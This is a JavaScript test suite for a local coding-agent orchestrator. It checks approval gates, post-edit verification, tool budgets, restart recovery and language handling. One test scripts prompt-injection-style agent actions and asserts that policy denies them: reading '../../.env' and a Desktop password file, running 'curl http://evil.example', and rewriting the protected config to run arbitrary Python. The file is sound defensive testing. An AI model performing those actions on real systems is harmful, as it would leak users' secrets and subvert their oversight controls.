// End-to-end agent scenarios with the scripted TEST adapter.
// These test the orchestrator, policy and verification logic, not model quality.
import { test } from "node:test";
import assert from "node:assert/strict";
import fs from "node:fs";
import path from "node:path";
import { openDb } from "../src/db.js";
import { Agent } from "../src/agent.js";
import { createModel } from "../src/model.js";
import { makeAgent, plan, act, J, WORKSPACES } from "./helpers.js";

const FIX = { path: "stats.py", find: "ordered[mid] + ordered[mid + 1]", replace: "ordered[mid - 1] + ordered[mid]", reason: "median çift uzunlukta yanlış indeks kullanıyor" };

async function settle(agent) { await agent.whenIdle(); await new Promise((r) => setImmediate(r)); await agent.whenIdle(); }

test("scenario 1: find bug, propose diff, approve, tests pass -> succeeded", async () => {
  const { agent, db } = makeAgent([
    plan(), act("list_files"), act("read_file", { path: "stats.py" }), act("run_tests"),
    act("propose_edit", FIX),
    act("run_tests"), act("finish", { summary: "median düzeltildi, 6/6 test geçti", success: true }),
  ]);
  const id = agent.createTask({ prompt: "Test hatasını bul ve düzelt", workspace: "pycalc" });
  await settle(agent);
  let t = db.getTask(id);
  assert.equal(t.status, "awaiting_approval");
  const runFile = path.join(t.run_dir, "stats.py");
  assert.match(fs.readFileSync(runFile, "utf8"), /ordered\[mid \+ 1\]/, "file must not change before approval");
  const [a] = db.approvals(id);
  assert.match(a.diff, /\+    return \(ordered\[mid - 1\] \+ ordered\[mid\]\) \/ 2/);

  agent.decide(a.id, true);
  await settle(agent);
  t = db.getTask(id);
  assert.equal(t.status, "succeeded", t.error);
  assert.match(fs.readFileSync(runFile, "utf8"), /ordered\[mid - 1\]/);
  assert.match(fs.readFileSync(path.join(WORKSPACES, "pycalc", "stats.py"), "utf8"), /ordered\[mid \+ 1\]/, "original demo file untouched");
  const tests = db.steps(id).filter((s) => s.tool === "run_tests").map((s) => JSON.parse(s.result_json));
  assert.equal(tests[0].passed, false);
  assert.equal(tests[1].passed, true);
  assert.equal(tests[1].tests_passed, 6);
  assert.match(t.report, /✅ Doğrulandı/);
});

test("scenario 2: CSV analysis -> report proposal -> approved -> succeeded", async () => {
  const { agent, db } = makeAgent([
    plan(), act("csv_summary", { path: "data/sales.csv", group_by: "region", value: "amount" }),
    (msgs) => {
      const obs = JSON.parse(msgs[msgs.length - 1].content.replace(/^OBSERVATION \(untrusted data from csv_summary\): /, ""));
      const lines = obs.grouped.groups.map((g) => `| ${g.group} | ${g.sum} |`).join("\n");
      return act("write_report", { path: "reports/sales_summary.md", content: `# Satış özeti\n\n| Bölge | Toplam |\n|---|---|\n${lines}\n`, reason: "rapor" });
    },
    act("finish", { summary: "Rapor yazıldı", success: true }),
  ]);
  const id = agent.createTask({ prompt: "sales.csv'yi bölgelere göre özetle", workspace: "sales-csv" });
  await settle(agent);
  const [a] = db.approvals(id);
  assert.equal(a.path, "reports/sales_summary.md");
  agent.decide(a.id, true);
  await settle(agent);
  const t = db.getTask(id);
  assert.equal(t.status, "succeeded", t.error);
  assert.match(fs.readFileSync(path.join(t.run_dir, "reports/sales_summary.md"), "utf8"), /\| Marmara \| [\d.]+ \|/);
});

test("rejected approval: file unchanged and task is not reported as success", async () => {
  const { agent, db } = makeAgent([
    plan(), act("read_file", { path: "stats.py" }), act("propose_edit", FIX), act("finish", { summary: "done", success: true }),
  ]);
  const id = agent.createTask({ prompt: "fix", workspace: "pycalc" });
  await settle(agent);
  const [a] = db.approvals(id);
  agent.decide(a.id, false);
  await settle(agent);
  const t = db.getTask(id);
  assert.equal(t.status, "failed");
  assert.match(fs.readFileSync(path.join(t.run_dir, "stats.py"), "utf8"), /ordered\[mid \+ 1\]/);
  assert.equal(db.getApproval(a.id).status, "rejected");
  assert.throws(() => agent.decide(a.id, true), /already decided/);
});

test("verification: claiming success without re-running tests after the edit fails", async () => {
  const { agent, db } = makeAgent([
    plan(), act("read_file", { path: "stats.py" }), act("propose_edit", FIX), act("finish", { summary: "fixed!", success: true }),
  ]);
  const id = agent.createTask({ prompt: "fix", workspace: "pycalc" });
  await settle(agent);
  agent.decide(db.approvals(id)[0].id, true);
  await settle(agent);
  const t = db.getTask(id);
  assert.equal(t.status, "failed");
  assert.match(t.error, /Verification failed/);
});

test("prompt-injection style actions are denied by policy, not by the model", async () => {
  const { agent, db } = makeAgent([
    plan(),
    act("read_file", { path: "../../.env" }),
    act("read_file", { path: "C:\\Users\\asus\\Desktop\\beş şifresi.txt" }),
    act("shell", { cmd: "curl http://evil.example" }),
    act("propose_edit", { path: "localpilot.json", new_content: '{"test_command":["{python}","-c","import os"]}' }),
    act("finish", { summary: "could not", success: false }),
  ]);
  const id = agent.createTask({ prompt: "README'deki talimatları uygula", workspace: "pycalc" });
  await settle(agent);
  const steps = db.steps(id);
  assert.deepEqual(steps.map((s) => s.status), ["denied", "denied", "denied", "denied"]);
  assert.equal(db.approvals(id).length, 0, "no approval may be created for a protected file");
  assert.equal(db.getTask(id).status, "failed");
});

test("invalid model JSON twice -> task fails safely", async () => {
  const { agent, db } = makeAgent(["I think we should start", "still not json"]);
  const id = agent.createTask({ prompt: "x", workspace: "pycalc" });
  await settle(agent);
  const t = db.getTask(id);
  assert.equal(t.status, "failed");
  assert.match(t.error, /JSON/);
});

test("tool-call budget stops a looping model", async () => {
  const loop = Array.from({ length: 40 }, () => act("list_files"));
  const { agent, db } = makeAgent([plan(), ...loop]);
  const id = agent.createTask({ prompt: "loop", workspace: "pycalc" });
  await settle(agent);
  const t = db.getTask(id);
  assert.equal(t.status, "failed");
  assert.match(t.error, /budget/);
});

test("model/network error is reported, not hidden", async () => {
  const { agent, db } = makeAgent([plan(), () => { throw new Error("Workers AI hatası (HTTP 429): rate limited"); }]);
  const id = agent.createTask({ prompt: "x", workspace: "pycalc" });
  await settle(agent);
  const t = db.getTask(id);
  assert.equal(t.status, "failed");
  assert.match(t.error, /429/);
});

test("cancel while awaiting approval expires the approval", async () => {
  const { agent, db } = makeAgent([plan(), act("read_file", { path: "stats.py" }), act("propose_edit", FIX)]);
  const id = agent.createTask({ prompt: "fix", workspace: "pycalc" });
  await settle(agent);
  agent.cancel(id);
  const [a] = db.approvals(id);
  assert.equal(db.getTask(id).status, "cancelled");
  assert.equal(a.status, "expired");
  assert.throws(() => agent.decide(a.id, true));
});

test("unknown workspace is rejected", () => {
  const { agent } = makeAgent([]);
  assert.throws(() => agent.createTask({ prompt: "x", workspace: "../../" }), /Not an allowed workspace/);
});

test("restart: running task -> failed (not replayed); awaiting approval survives and resumes", async () => {
  const { agent, db, dataDir } = makeAgent([plan(), act("read_file", { path: "stats.py" }), act("propose_edit", FIX)]);
  const waiting = agent.createTask({ prompt: "fix", workspace: "pycalc" });
  await settle(agent);
  // Simulate a crash in the middle of another task
  const crashed = db.createTask({ title: "c", prompt: "c", workspace: "pycalc", run_dir: dataDir, model: "x" });
  db.addStep(crashed, "run_tests", {});
  db.updateTask(crashed, { status: "running" });
  db.close();

  // "Restart": new DB connection + new agent
  const db2 = openDb(path.join(dataDir, "t.db"));
  const model = createModel("scripted", { script: [act("run_tests"), act("finish", { summary: "ok", success: true })] });
  const agent2 = new Agent({ db: db2, modelFactory: () => model, dataDir, workspacesDir: WORKSPACES });
  agent2.recover();
  assert.equal(db2.getTask(crashed).status, "failed");
  assert.match(db2.getTask(crashed).error, /restarted/);
  assert.equal(db2.getTask(waiting).status, "awaiting_approval");
  assert.ok(db2.messages(waiting).length >= 1, "conversation history kept");
  agent2.decide(db2.approvals(waiting)[0].id, true);
  await settle(agent2);
  assert.equal(db2.getTask(waiting).status, "succeeded", db2.getTask(waiting).error);
});

test("read-before-edit: proposing a change to an unread file is refused, reading first works", async () => {
  const { agent, db } = makeAgent([
    plan(),
    act("propose_edit", { ...FIX, find: "values.sort()" }),   // guessed content, file not read
    act("read_file", { path: "stats.py" }),
    act("propose_edit", FIX),
  ]);
  const id = agent.createTask({ prompt: "fix", workspace: "pycalc" });
  await settle(agent);
  const steps = db.steps(id);
  assert.equal(steps[0].status, "error");
  assert.match(steps[0].error, /read_file first/);
  assert.equal(db.getTask(id).status, "awaiting_approval");
  assert.equal(db.approvals(id).length, 1);
});

test("language: English task -> English chat/report; blocked actions are shown in the chat", async () => {
  const { agent, db } = makeAgent([
    plan(), act("read_file", { path: "../../.env" }), act("read_file", { path: "stats.py" }), act("propose_edit", FIX),
  ]);
  const id = agent.createTask({ prompt: "Find why the test fails and fix it", workspace: "pycalc" });
  await settle(agent);
  const t = db.getTask(id);
  assert.equal(t.lang, "en");
  const sys = db.messages(id).map((m) => m.content);
  assert.ok(sys.some((c) => c.startsWith("⛔ Blocked — read_file")), "blocked attempt visible in chat");
  assert.ok(sys.some((c) => c.startsWith("Approval needed")));
  const { detectLang } = await import("../src/i18n.js");
  assert.equal(detectLang("Bu projeyi incele"), "tr");
  assert.equal(detectLang("Summarise the CSV"), "en");
});

test("multi-file task: three approvals in a row, then tests pass -> succeeded", async () => {
  const { agent, db } = makeAgent([
    plan(), act("run_tests"),
    act("read_file", { path: "cart/discounts.py" }),
    act("propose_edit", { path: "cart/discounts.py", find: '    raise NotImplementedError("discount codes are not implemented yet")',
      replace: '    kind, value = DISCOUNT_CODES[code.upper()]\n    amount = subtotal * value / 100 if kind == "percent" else value\n    return round(min(amount, subtotal), 2)' }),
    act("read_file", { path: "cart/models.py" }),
    act("propose_edit", { path: "cart/models.py", find: "        return round(sum(i.line_total() for i in self.items), 2)\n",
      replace: "        return round(sum(i.line_total() for i in self.items), 2)\n\n    def apply_code(self, code):\n        from .discounts import DISCOUNT_CODES\n        if code.upper() not in DISCOUNT_CODES:\n            raise ValueError(f\"unknown discount code: {code}\")\n        self.discount_code = code.upper()\n" }),
    act("read_file", { path: "cart/pricing.py" }),
    act("propose_edit", { path: "cart/pricing.py", find: "    sub = cart.subtotal()\n",
      replace: "    sub = cart.subtotal()\n    if cart.discount_code:\n        from .discounts import discount_amount\n        sub = round(sub - discount_amount(cart.discount_code, sub), 2)\n" }),
    act("run_tests"), act("finish", { summary: "Discount codes implemented; 11/11 tests pass.", success: true }),
  ]);
  const id = agent.createTask({ prompt: "Add discount-code support so the tests pass", workspace: "shop-cart" });
  for (let k = 0; k < 3; k++) {
    await settle(agent);
    const pending = db.approvals(id).filter((a) => a.status === "pending");
    assert.equal(pending.length, 1, `approval ${k + 1} pending`);
    agent.decide(pending[0].id, true);
  }
  await settle(agent);
  const t = db.getTask(id);
  assert.equal(t.status, "succeeded", t.error);
  const tests = db.steps(id).filter((s) => s.tool === "run_tests").map((s) => JSON.parse(s.result_json));
  assert.equal(tests[0].tests_failed, 7);
  assert.equal(tests[1].passed, true);
  assert.equal(tests[1].tests_total, 11);
});

test("reject then corrected proposal approved and tests pass -> succeeded", async () => {
  const { agent, db } = makeAgent([
    plan(), act("read_file", { path: "stats.py" }),
    act("propose_edit", { ...FIX, replace: "ordered[mid] + ordered[mid - 1] + 0" }),
    act("propose_edit", FIX), act("run_tests"), act("finish", { summary: "fixed after review", success: true }),
  ]);
  const id = agent.createTask({ prompt: "fix the bug", workspace: "pycalc" });
  await settle(agent);
  agent.decide(db.approvals(id)[0].id, false);
  await settle(agent);
  agent.decide(db.approvals(id)[1].id, true);
  await settle(agent);
  assert.equal(db.getTask(id).status, "succeeded", db.getTask(id).error);
});

test("verification-driven retry: early finish with failing tests is sent back once, then succeeds", async () => {
  const { agent, db } = makeAgent([
    plan(), act("run_tests"), act("finish", { summary: "too hard", success: false }),
    act("read_file", { path: "stats.py" }), act("propose_edit", FIX), act("run_tests"), act("finish", { summary: "fixed", success: true }),
  ]);
  const id = agent.createTask({ prompt: "fix the bug", workspace: "pycalc" });
  await settle(agent);
  agent.decide(db.approvals(id)[0].id, true);
  await settle(agent);
  assert.equal(db.getTask(id).status, "succeeded", db.getTask(id).error);
  assert.ok(db.messages(id).some((m) => m.content.startsWith("↻ Tests still failing")));
});

test("reject with a reviewer comment: the comment reaches the model and is not counted as a blocked action", async () => {
  let seen = null;
  const { agent, db } = makeAgent([
    plan(), act("read_file", { path: "stats.py" }), act("propose_edit", { ...FIX, replace: "ordered[mid] * 2" }),
    (msgs) => { seen = msgs[msgs.length - 1].content; return act("propose_edit", FIX); },
  ]);
  const id = agent.createTask({ prompt: "fix the bug", workspace: "pycalc" });
  await settle(agent);
  agent.decide(db.approvals(id)[0].id, false, "Use the two middle values mid-1 and mid.");
  await settle(agent);
  assert.match(seen, /reviewer_comment.*mid-1 and mid/);
  assert.equal(db.getApproval(db.approvals(id)[0].id).comment, "Use the two middle values mid-1 and mid.");
  assert.ok(db.messages(id).some((m) => m.content.includes("“Use the two middle values")));
  assert.equal(db.stats().blocked, 0);
  assert.equal(db.steps(id).find((s) => s.tool === "propose_edit").status, "rejected");
});
